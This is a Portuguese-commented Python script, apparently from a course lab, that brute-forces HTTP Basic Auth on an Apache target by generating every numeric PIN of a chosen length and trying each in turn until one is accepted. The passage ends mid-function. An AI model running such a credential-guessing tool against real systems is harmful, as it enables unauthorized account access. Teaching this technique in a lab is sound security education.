# itertools: biblioteca padrao do Python para gerar combinacoes,
# permutacoes e sequencias. Vamos usar para gerar a wordlist numerica.
import itertools

# requests: biblioteca para fazer chamadas HTTP (GET, POST, etc.)
# Precisa estar instalada no venv (pip install requests).
import requests

# helpers: nosso proprio modulo, com as funcoes compartilhadas da suite
# (banner, salvar_resultado). Construido na Aula 2.
import helpers


def gerar_wordlist_numerica(tamanho):
    """
    Gera todas as combinacoes numericas possiveis com 'tamanho' digitos.

    Exemplo: gerar_wordlist_numerica(2) devolve
    ['00', '01', '02', ..., '98', '99']  (100 combinacoes)

    Isso substitui o que uma ferramenta pronta como o 'crunch' faria.
    """
    # itertools.product gera o "produto cartesiano": todas as formas
    # de combinar os digitos 0-9, repetindo 'tamanho' vezes.
    # Ex.: product("01", repeat=2) -> ('0','0') ('0','1') ('1','0') ('1','1')
    combinacoes = itertools.product("0123456789", repeat=tamanho)

    # cada combinacao vem como uma tupla de caracteres, ex: ('7','4','1')
    # "".join(c) transforma a tupla numa string: "741"
    return ["".join(c) for c in combinacoes]


def testar_senha(url, usuario, senha):
    """
    Testa UM par usuario/senha contra o alvo.

    Retorna True se a senha foi aceita (HTTP 200),
    False caso contrario (HTTP 401 - nao autorizado).
    """
    # auth=(usuario, senha) faz o 'requests' montar o cabecalho de
    # HTTP Basic Auth automaticamente - nao precisamos fazer isso na mao.
    # timeout=3 evita que o programa trave esperando um alvo que nao responde.
    resposta = requests.get(url, auth=(usuario, senha), timeout=3)

    # status_code e o codigo de resposta HTTP.
    # 200 = OK (autenticado com sucesso)
    # 401 = Unauthorized (usuario ou senha errados)
    return resposta.status_code == 200


def executar():
    """
    Funcao principal da ferramenta. Segue o CONTRATO da suite:
    toda ferramenta expoe uma funcao chamada executar(), sem parametros,
    para que o main.py consiga chamar qualquer uma do mesmo jeito.
    """
    # banner() e uma funcao do helpers.py que imprime um titulo formatado
    helpers.banner("Forca Bruta — Apache + HTML estatico (Basic Auth)")

    # input() sempre devolve uma string; .strip() remove espacos das pontas
    alvo = input("IP do alvo (VM do laboratorio): ").strip()

    # 'or "admin"' e um atalho: se o usuario so apertar Enter (string vazia,
    # que o Python considera "falsa"), usamos "admin" como padrao
    usuario = input("Usuario alvo [admin]: ").strip() or "admin"

    # int() converte o texto digitado em numero inteiro
    tamanho = int(input("Tamanho do PIN [3]: ") or 3)

    # f-string: monta a URL juntando o IP digitado
    url = f"http://{alvo}/"

    # gera a lista completa de senhas a testar
    senhas = gerar_wordlist_numerica(tamanho)
    print(f"\nTestando {len(senhas)} combinacoes contra {url} ...\n")

    encontrada = None  # comeca como "nao encontrada ainda"

    # enumerate(..., start=1) percorre a lista E numera cada item,
    # comecando do 1 (util para mostrar o progresso)
    for indice, senha in enumerate(senhas, start=1):

        # testa a senha atual contra o alvo
        if testar_senha(url, usuario, senha):
            encontrada = senha
            break   # para o laco assim que encontrar - nao precisa continuar

        # a cada 100 tentativas, mostra um aviso de progresso
        if indice % 100 == 0:
            print(f"  ... {indice} senhas testadas")

    # monta a linha final do relatorio, dependendo do resultado
    if encontrada:
        texto = f"[SUCESSO] {usuario}:{encontrada}"
    else:
        texto = "Nenhuma senha encontrada."

    print("\n  " + texto + "\n")

    # salvar_resultado() e do helpers.py: grava o texto num arquivo